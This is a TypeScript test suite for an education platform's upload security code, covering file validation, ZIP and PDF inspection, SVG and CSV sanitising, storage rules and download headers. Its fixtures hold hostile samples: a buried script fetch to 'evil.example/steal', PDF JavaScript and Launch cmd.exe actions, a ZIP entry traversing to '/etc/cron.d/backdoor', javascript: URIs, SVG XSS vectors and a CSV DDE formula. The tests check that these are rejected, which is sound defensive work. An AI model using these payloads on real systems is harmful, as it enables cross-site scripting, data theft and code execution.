/// <reference types="node" />
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import type { AddressInfo } from 'node:net';

import {
  UPLOAD_MAX_BYTES,
  detectBinaryMagicMime,
  generateRandomizedStorageKey,
  inspectZipContainerSafety,
  isBlockedDangerousFilename,
  sanitizeSvgMarkupStrict,
  sanitizeUploadFilename,
  validateBinaryUploadBytes,
} from '../src/utils/fileSecurity';
import { normalizeSourceUrl, parseEmbeddableMedia } from '../src/utils/mediaEmbed';
import { sanitizeDownloadFilename } from '../src/utils/safeHelpers';
import { escapeCsvCell } from '../src/utils/learnerProgressReporting';
import { buildSecureDownloadHeaders } from '../src/utils/backendSecurity';
import { attachCentralizedApiErrorHandler, createExpressApp } from '../server';
import { handleWorkerRequest } from '../worker';

const ROOT_DIR = process.cwd();

function readWorkspaceFile(relPath: string): string {
  return fs.readFileSync(path.join(ROOT_DIR, relPath), 'utf8');
}

function asciiBytes(text: string): Uint8Array {
  return new TextEncoder().encode(text);
}

function buildMinimalZipBuffer(entryNames: string[]): Uint8Array {
  const chunks: number[] = [];
  for (const name of entryNames) {
    const nameBytes = Array.from(asciiBytes(name));
    const header = new Uint8Array(30 + nameBytes.length);
    const view = new DataView(header.buffer);
    header[0] = 0x50;
    header[1] = 0x4b;
    header[2] = 0x03;
    header[3] = 0x04;
    view.setUint16(4, 20, true);
    view.setUint16(26, nameBytes.length, true);
    header.set(nameBytes, 30);
    chunks.push(...header);
  }
  // End of Central Directory marker
  chunks.push(0x50, 0x4b, 0x05, 0x06, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0);
  return new Uint8Array(chunks);
}

function toBase64(bytes: Uint8Array): string {
  let bin = '';
  for (let i = 0; i < bytes.length; i++) {
    bin += String.fromCharCode(bytes[i]);
  }
  return btoa(bin);
}

describe('A. File Upload Validation, Binary Inspection & Malware Protection', () => {
  it('accepts legitimate uploads across documents, OOXML archives, images, SVG logos, video, and audio', () => {
    const cleanPdf = asciiBytes('%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n');
    const cleanDocx = buildMinimalZipBuffer(['[Content_Types].xml', 'word/document.xml']);
    const cleanZip = buildMinimalZipBuffer(['notes.txt', 'data.csv']);
    const cleanCsv = asciiBytes('learner,score\nAlice,95\n');
    const cleanSvg = asciiBytes('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><circle cx="5" cy="5" r="4"/></svg>');

    const pdfRes = validateBinaryUploadBytes(cleanPdf, 'week1_notes.pdf', 'document');
    assert.equal(pdfRes.valid, true);
    assert.equal(pdfRes.detectedMime, 'application/pdf');

    const docxRes = validateBinaryUploadBytes(cleanDocx, 'Lab Report.docx', 'document');
    assert.equal(docxRes.valid, true);
    assert.equal(
      docxRes.detectedMime,
      'application/vnd.openxmlformats-officedocument.wordprocessingml.document'
    );
    assert.equal(docxRes.sanitizedFileName, 'Lab_Report.docx');

    assert.equal(validateBinaryUploadBytes(cleanZip, 'dataset.zip', 'document').valid, true);
    assert.equal(validateBinaryUploadBytes(cleanCsv, 'grades.csv', 'document').detectedMime, 'text/csv');
    assert.equal(validateBinaryUploadBytes(cleanSvg, 'partner.svg', 'logo').detectedMime, 'image/svg+xml');
  });

  it('rejects OLE2 .msi installer CLSID spoofed as .doc and PDFs with embedded JS or Launch actions', () => {
    const ole2Msi = new Uint8Array(64);
    ole2Msi.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], 0);
    // Windows Installer CLSID {000C1084-0000-0000-C000-000000000046}
    ole2Msi.set(
      [0x84, 0x10, 0x0c, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46],
      16
    );
    assert.equal(detectBinaryMagicMime(ole2Msi).category, 'dangerous');
    assert.equal(validateBinaryUploadBytes(ole2Msi, 'contract.doc', 'document').valid, false);

    const jsPdf = asciiBytes('%PDF-1.7\n1 0 obj\n<< /S /JavaScript /JS (app.alert(1)) >>\nendobj\n');
    const launchPdf = asciiBytes('%PDF-1.7\n1 0 obj\n<< /Type /Action /S /Launch /F (cmd.exe) >>\nendobj\n');
    const openActionUriPdf = asciiBytes('%PDF-1.7\n<< /OpenAction << /S /URI /URI (https://evil.example) >> >>');

    assert.equal(validateBinaryUploadBytes(jsPdf, 'malicious.pdf', 'document').valid, false);
    assert.equal(validateBinaryUploadBytes(launchPdf, 'exploit.pdf', 'document').valid, false);
    assert.equal(validateBinaryUploadBytes(openActionUriPdf, 'beacon.pdf', 'document').valid, false);
  });

  it('rejects ZIP archives with path traversal or dangerous payloads, fake OOXML archives, and deep text polyglots', () => {
    const traversalZip = buildMinimalZipBuffer(['readme.txt', '../../etc/cron.d/backdoor']);
    const exeInsideZip = buildMinimalZipBuffer(['notes.pdf', 'launcher.exe']);
    const fakeDocxZip = buildMinimalZipBuffer(['payload.txt']);

    assert.equal(inspectZipContainerSafety(traversalZip).safe, false);
    assert.equal(validateBinaryUploadBytes(traversalZip, 'bundle.zip', 'document').valid, false);
    assert.equal(validateBinaryUploadBytes(exeInsideZip, 'bundle.zip', 'document').valid, false);
    assert.equal(validateBinaryUploadBytes(fakeDocxZip, 'fake.docx', 'document').valid, false);

    // HTML/XSS payload hidden beyond the initial 1 KB header inside a .txt document
    const padding = 'A'.repeat(2500);
    const deepXssTxt = asciiBytes(`${padding}\n<script>fetch("https://evil.example/steal")</script>\n`);
    assert.equal(validateBinaryUploadBytes(deepXssTxt, 'notes.txt', 'document').valid, false);
  });

  it('enforces binary-to-extension consistency, filename sanitization, and unpredictable storage keys', () => {
    const pngBytes = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0]);
    const pdfBytes = asciiBytes('%PDF-1.7\n');

    // Extension mismatch spoofing
    assert.equal(validateBinaryUploadBytes(pngBytes, 'spoofed.pdf', 'document').valid, false);
    assert.equal(validateBinaryUploadBytes(pdfBytes, 'spoofed.png', 'image').valid, false);

    // Hidden dot-files and blocked extensions
    assert.equal(isBlockedDangerousFilename('.htaccess').blocked, true);
    assert.equal(isBlockedDangerousFilename('payload.svgz').blocked, true);
    assert.equal(isBlockedDangerousFilename('invoice.ps1.pdf').blocked, true);

    assert.equal(sanitizeUploadFilename('../../etc/my doc?.pdf'), 'my_doc.pdf');
    assert.equal(sanitizeDownloadFilename('../../shell.exe'), 'shell_safe.txt');
    assert.equal(sanitizeDownloadFilename('report.html'), 'report_safe.txt');

    const key1 = generateRandomizedStorageKey('submissions/user1', 'application/pdf');
    const key2 = generateRandomizedStorageKey('submissions/user1', 'application/pdf');
    assert.match(key1, /^submissions\/user1\/[a-z0-9]+_[a-f0-9]{24}\.pdf$/);
    assert.notEqual(key1, key2);
  });
});

describe('B. Document Preview XSS, Host-Spoofing, SVG & CSV Formula Protection', () => {
  it('blocks dangerous data: URIs, javascript:/vbscript: schemes, credentials, and host-spoofing in mediaEmbed', () => {
    assert.equal(parseEmbeddableMedia('data:text/html,<script>alert(1)</script>').canEmbed, false);
    assert.equal(parseEmbeddableMedia('data:image/svg+xml;base64,PHN2Zy8+').canEmbed, false);
    assert.equal(parseEmbeddableMedia('data:application/zip;base64,UEsDBAoAAAAA').canEmbed, false);
    assert.equal(parseEmbeddableMedia('javascript:alert(document.cookie)').canEmbed, false);
    assert.equal(parseEmbeddableMedia('vbscript:msgbox(1)').canEmbed, false);
    assert.equal(parseEmbeddableMedia('https://user:pass@cdn.example.com/doc.pdf').canEmbed, false);
    assert.equal(normalizeSourceUrl('javascript:alert(1)'), '');

    // Host-spoofing check: ?dropbox.com=1 must NOT trigger Dropbox viewer rewrite
    const spoofedDropbox = parseEmbeddableMedia('https://evil.example/file?dropbox.com=1');
    assert.equal(spoofedDropbox.embedUrl.includes('raw=1'), false);

    // Safe embeds preserved
    const validPdfData = parseEmbeddableMedia('data:application/pdf;base64,JVBERi0xLjcK');
    assert.equal(validPdfData.canEmbed, true);
    assert.equal(validPdfData.type, 'pdf_embed');

    const validYt = parseEmbeddableMedia('https://youtu.be/dQw4w9WgXcQ');
    assert.equal(validYt.canEmbed, true);
    assert.equal(validYt.platform, 'youtube');
  });

  it('strips SVG stylesheet/handler/animate XSS vectors and neutralizes CSV formula cells', () => {
    const dirtySvg =
      '<?xml-stylesheet href="https://evil.example/x.css"?><svg><handler ev:event="load">alert(1)</handler><animate attributeName="href" to="javascript:alert(1)"/><use href="https://evil.example/sprite.svg#x"/><circle cx="4" cy="4" r="3"/></svg>';
    const cleaned = sanitizeSvgMarkupStrict(dirtySvg);
    assert.equal(cleaned.includes('xml-stylesheet'), false);
    assert.equal(cleaned.includes('<handler'), false);
    assert.equal(cleaned.includes('<animate'), false);
    assert.equal(cleaned.includes('https://evil.example'), false);
    assert.equal(cleaned.includes('<circle'), true);

    assert.equal(escapeCsvCell("=CMD|' /C calc'!A0"), "'=CMD|' /C calc'!A0");
    assert.equal(escapeCsvCell('+1+1'), "'+1+1");
    assert.equal(escapeCsvCell('-2+3'), "'-2+3");
    assert.equal(escapeCsvCell('@SUM(1,1)'), `"'@SUM(1,1)"`);
    assert.equal(escapeCsvCell('Normal Learner'), 'Normal Learner');
  });
});

describe('C. Storage & Firestore File Rules Enforcement Checks', () => {
  const storageRules = readWorkspaceFile('storage.rules');
  const firestoreRules = readWorkspaceFile('firestore.rules');

  it('enforces email verification, strict filename regex, SVG denial, and anti-overwrite across Storage buckets', () => {
    assert.match(storageRules, /function isVerifiedSignedIn\(\)\s*\{\s*return isSignedIn\(\) && request\.auth\.token\.email_verified == true;/);
    assert.match(storageRules, /fileName\.matches\('\^\[a-zA-Z0-9\]\[a-zA-Z0-9\._-\]\{0,159\}\$'\)/);
    assert.match(storageRules, /svg\|svgz\|xml/);
    assert.match(storageRules, /match \/users\/\{userId\}\/avatar\/\{fileName\}[\s\S]*?resource == null[\s\S]*?allow update: if false;/);
    assert.match(storageRules, /match \/courses\/\{courseId\}\/materials\/\{fileName\}[\s\S]*?resource == null[\s\S]*?allow update: if false;/);
    assert.match(storageRules, /match \/public\/\{section\}\/\{fileName\}[\s\S]*?resource == null[\s\S]*?allow update: if false;/);
  });

  it('enforces safe media/attachment URL allowlists and blocks quarantined submission creation in Firestore', () => {
    assert.match(firestoreRules, /function isSafeAttachmentOrMediaValue\(val\)/);
    assert.match(firestoreRules, /isSafeAttachmentOrMediaValue\(data\.attachmentUrl\)/);
    assert.match(firestoreRules, /isSafeAttachmentOrMediaValue\(data\.mediaUrl\)/);
    assert.match(
      firestoreRules,
      /match \/submissions\/\{submissionId\}[\s\S]*?allow create:[\s\S]*?incoming\(\)\.attachmentScanStatus in \['verified_clean', 'pending_scan'\]/
    );
  });
});

describe('D. Backend /api/files/validate & Secure Download Response Headers', () => {
  it('buildSecureDownloadHeaders forces attachment & octet-stream on unknown/active MIME types with no-store & sandbox CSP', () => {
    const htmlHeaders = buildSecureDownloadHeaders({
      fileName: '../../evil.html',
      mimeType: 'text/html',
      inline: true,
    });
    assert.equal(htmlHeaders['Content-Type'], 'application/octet-stream');
    assert.equal(htmlHeaders['Content-Disposition'], 'attachment; filename="evil.bin"');
    assert.equal(htmlHeaders['X-Content-Type-Options'], 'nosniff');
    assert.equal(htmlHeaders['Cache-Control'], 'private, no-store, no-cache, must-revalidate');
    assert.equal(htmlHeaders['Content-Security-Policy'], "default-src 'none'; sandbox");

    const pdfHeaders = buildSecureDownloadHeaders({
      fileName: 'syllabus 2026.pdf',
      mimeType: 'application/pdf',
      inline: false,
    });
    assert.equal(pdfHeaders['Content-Type'], 'application/pdf');
    assert.equal(pdfHeaders['Content-Disposition'], 'attachment; filename="syllabus_2026.pdf"');
  });

  it('Express & Cloudflare Worker enforce auth, email verification, CSRF, binary verification, and randomized storage keys on POST /api/files/validate', async () => {
    const app = createExpressApp({
      tokenVerifier: async (headers) => {
        const auth =
          typeof headers === 'object' && headers && 'authorization' in headers
            ? String((headers as Record<string, unknown>).authorization || '')
            : '';
        if (auth === 'Bearer valid-verified') {
          return {
            valid: true,
            uid: 'learner_007',
            emailVerified: true,
            claims: {},
          };
        }
        if (auth === 'Bearer unverified-token') {
          return {
            valid: true,
            uid: 'learner_unverified',
            emailVerified: false,
            claims: {},
          };
        }
        return {
          valid: false,
          status: 401,
          code: 'missing_token',
          error: 'Authentication required.',
        };
      },
    });
    attachCentralizedApiErrorHandler(app);

    const server = http.createServer(app);
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));
    const { port } = server.address() as AddressInfo;
    const baseUrl = `http://127.0.0.1:${port}`;

    try {
      const pdfHeaderB64 = toBase64(asciiBytes('%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n'));
      const exeHeaderB64 = toBase64(new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00]));

      // 1. Unauthenticated -> 401
      const unauthRes = await fetch(`${baseUrl}/api/files/validate`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Origin: 'http://localhost:3000' },
        body: JSON.stringify({
          fileName: 'homework.pdf',
          category: 'document',
          sizeBytes: 1024,
          headerBase64: pdfHeaderB64,
        }),
      });
      assert.equal(unauthRes.status, 401);

      // 2. Unverified email -> 403
      const unverifiedRes = await fetch(`${baseUrl}/api/files/validate`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Origin: 'http://localhost:3000',
          Authorization: 'Bearer unverified-token',
        },
        body: JSON.stringify({
          fileName: 'homework.pdf',
          category: 'document',
          sizeBytes: 1024,
          headerBase64: pdfHeaderB64,
        }),
      });
      assert.equal(unverifiedRes.status, 403);

      // 3. Untrusted Cross-Site Origin -> 403
      const csrfRes = await fetch(`${baseUrl}/api/files/validate`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Origin: 'https://evil-attacker.example',
          Authorization: 'Bearer valid-verified',
        },
        body: JSON.stringify({
          fileName: 'homework.pdf',
          category: 'document',
          sizeBytes: 1024,
          headerBase64: pdfHeaderB64,
        }),
      });
      assert.equal(csrfRes.status, 403);

      // 4. Disguised MZ executable renamed as .pdf -> 415
      const spoofingRes = await fetch(`${baseUrl}/api/files/validate`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Origin: 'http://localhost:3000',
          Authorization: 'Bearer valid-verified',
        },
        body: JSON.stringify({
          fileName: 'homework.pdf',
          category: 'document',
          sizeBytes: 1024,
          headerBase64: exeHeaderB64,
        }),
      });
      assert.equal(spoofingRes.status, 415);

      // 5. Oversized file -> 413
      const oversizedRes = await fetch(`${baseUrl}/api/files/validate`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Origin: 'http://localhost:3000',
          Authorization: 'Bearer valid-verified',
        },
        body: JSON.stringify({
          fileName: 'homework.pdf',
          category: 'document',
          sizeBytes: UPLOAD_MAX_BYTES.document + 1,
          headerBase64: pdfHeaderB64,
        }),
      });
      assert.equal(oversizedRes.status, 413);

      // 6. Valid PDF upload -> 200 with randomized UID-scoped key + secure download headers
      const validRes = await fetch(`${baseUrl}/api/files/validate`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Origin: 'http://localhost:3000',
          Authorization: 'Bearer valid-verified',
        },
        body: JSON.stringify({
          fileName: 'Week 2 Notes?.pdf',
          category: 'document',
          sizeBytes: 1024,
          headerBase64: pdfHeaderB64,
          scope: 'submission',
        }),
      });
      assert.equal(validRes.status, 200);
      const validBody = (await validRes.json()) as {
        ok: boolean;
        verifiedMime: string;
        sanitizedFileName: string;
        storageObjectKey: string;
        scanStatus: string;
        downloadPolicy: { headers: Record<string, string>; signedUrlMaxTtlSeconds: number };
      };
      assert.equal(validBody.ok, true);
      assert.equal(validBody.verifiedMime, 'application/pdf');
      assert.equal(validBody.sanitizedFileName, 'Week_2_Notes.pdf');
      assert.match(validBody.storageObjectKey, /^submission\/learner_007\/[a-z0-9]+_[a-f0-9]{24}\.pdf$/);
      assert.equal(validBody.scanStatus, 'verified_clean');
      assert.equal(validBody.downloadPolicy.signedUrlMaxTtlSeconds, 300);
      assert.equal(validBody.downloadPolicy.headers['X-Content-Type-Options'], 'nosniff');
      assert.equal(validBody.downloadPolicy.headers['Content-Disposition'], 'attachment; filename="Week_2_Notes.pdf"');

      // 7. Cloudflare Worker parity check
      const workerRes = await handleWorkerRequest(
        new Request('https://sportech-education.sportechinnovationsug.workers.dev/api/files/validate', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            Origin: 'https://sportech-education.sportechinnovationsug.workers.dev',
            Authorization: 'Bearer valid-verified',
          },
          body: JSON.stringify({
            fileName: 'syllabus.pdf',
            category: 'document',
            sizeBytes: 1024,
            headerBase64: pdfHeaderB64,
            scope: 'material',
          }),
        }),
        {},
        {
          tokenVerifier: async () => ({
            valid: true,
            uid: 'admin_001',
            emailVerified: true,
            claims: {},
          }),
        }
      );
      assert.equal(workerRes.status, 200);
      const workerBody = (await workerRes.json()) as { storageObjectKey: string; verifiedMime: string };
      assert.equal(workerBody.verifiedMime, 'application/pdf');
      assert.match(workerBody.storageObjectKey, /^material\/admin_001\/[a-z0-9]+_[a-f0-9]{24}\.pdf$/);
    } finally {
      server.close();
    }
  });
});
